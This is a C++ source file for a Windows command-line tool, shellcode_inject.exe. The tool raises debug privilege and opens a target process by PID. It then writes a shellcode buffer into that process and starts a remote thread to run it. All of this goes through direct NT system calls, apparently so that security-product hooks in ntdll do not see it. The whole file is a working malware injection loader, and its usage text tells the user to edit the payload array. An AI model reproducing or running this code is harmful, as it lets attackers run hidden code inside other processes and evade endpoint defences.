#ifdef _WIN32

#include "../payload/shellcode.hpp"
#include "../syscall/nt_direct.hpp"

#include <Windows.h>
#include <winternl.h>

#include <cstdio>
#include <cstring>

namespace {

constexpr ACCESS_MASK kProcessAccess =
    PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ;

bool EnableDebugPrivilege() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) {
        return false;
    }

    LUID luid{};
    if (!LookupPrivilegeValueW(nullptr, SE_DEBUG_NAME, &luid)) {
        CloseHandle(token);
        return false;
    }

    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr);
    const DWORD err = GetLastError();
    CloseHandle(token);
    return err == ERROR_SUCCESS;
}

void PrintNt(const char* step, NTSTATUS st) {
    std::fprintf(stderr, "%s 0x%08lX\n", step, static_cast<unsigned long>(st));
}

bool InjectShellcode(DWORD pid, bool wait) {
    NtDirectTable table{};
    if (!NtDirectInit(table)) {
        std::fprintf(stderr, "falha resolver SSN ntdll\n");
        return false;
    }

    EnableDebugPrivilege();

    CLIENT_ID cid{};
    cid.UniqueProcess = reinterpret_cast<HANDLE>(static_cast<ULONG_PTR>(pid));
    cid.UniqueThread = nullptr;

    OBJECT_ATTRIBUTES oa{};
    InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);

    HANDLE process = nullptr;
    NTSTATUS st = NtDirectOpenProcess(&process, kProcessAccess, &oa, &cid);
    if (st < 0 || process == nullptr) {
        PrintNt("NtOpenProcess", st);
        NtDirectShutdown();
        return false;
    }

    PVOID remote = nullptr;
    SIZE_T size = sizeof(shellcode);
    st = NtDirectAllocateVirtualMemory(process, &remote, 0, &size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (st < 0 || remote == nullptr) {
        PrintNt("NtAllocateVirtualMemory", st);
        NtDirectClose(process);
        NtDirectShutdown();
        return false;
    }

    SIZE_T written = 0;
    st = NtDirectWriteVirtualMemory(process, remote, shellcode, sizeof(shellcode), &written);
    if (st < 0 || written != sizeof(shellcode)) {
        PrintNt("NtWriteVirtualMemory", st);
        NtDirectClose(process);
        NtDirectShutdown();
        return false;
    }

    PVOID protBase = remote;
    SIZE_T protSize = size;
    ULONG oldProt = 0;
    st = NtDirectProtectVirtualMemory(process, &protBase, &protSize, PAGE_EXECUTE_READ, &oldProt);
    if (st < 0) {
        PrintNt("NtProtectVirtualMemory", st);
        NtDirectClose(process);
        NtDirectShutdown();
        return false;
    }

    HANDLE thread = nullptr;
    st = NtDirectCreateThreadEx(
        &thread,
        THREAD_ALL_ACCESS,
        nullptr,
        process,
        remote,
        nullptr,
        0,
        0,
        0,
        0,
        nullptr);
    if (st < 0 || thread == nullptr) {
        PrintNt("NtCreateThreadEx", st);
        NtDirectClose(process);
        NtDirectShutdown();
        return false;
    }

    std::printf(
        "ok pid=%lu base=%p size=%zu ssn(open/alloc/write/prot/thread)=%u/%u/%u/%u/%u\n",
        pid,
        remote,
        sizeof(shellcode),
        table.openProcess,
        table.allocateVirtualMemory,
        table.writeVirtualMemory,
        table.protectVirtualMemory,
        table.createThreadEx);

    if (wait) {
        st = NtDirectWaitForSingleObject(thread, FALSE, nullptr);
        if (st < 0) {
            PrintNt("NtWaitForSingleObject", st);
        }
    }

    NtDirectClose(thread);
    NtDirectClose(process);
    NtDirectShutdown();
    return true;
}

void Usage() {
    std::fprintf(stderr, "uso: shellcode_inject.exe <pid> [--wait]\n");
    std::fprintf(stderr, "payload: payload/shellcode.cpp (edita shellcode[])\n");
}

} 

int main(int argc, char** argv) {
    if (argc < 2) {
        Usage();
        return 1;
    }

    const DWORD pid = static_cast<DWORD>(strtoul(argv[1], nullptr, 10));
    if (pid == 0) {
        Usage();
        return 1;
    }

    bool wait = false;
    if (argc >= 3 && strcmp(argv[2], "--wait") == 0) {
        wait = true;
    }

    if (!InjectShellcode(pid, wait)) {
        return 1;
    }
    return 0;
}

#else

int main() {
    return 0;
}

#endif
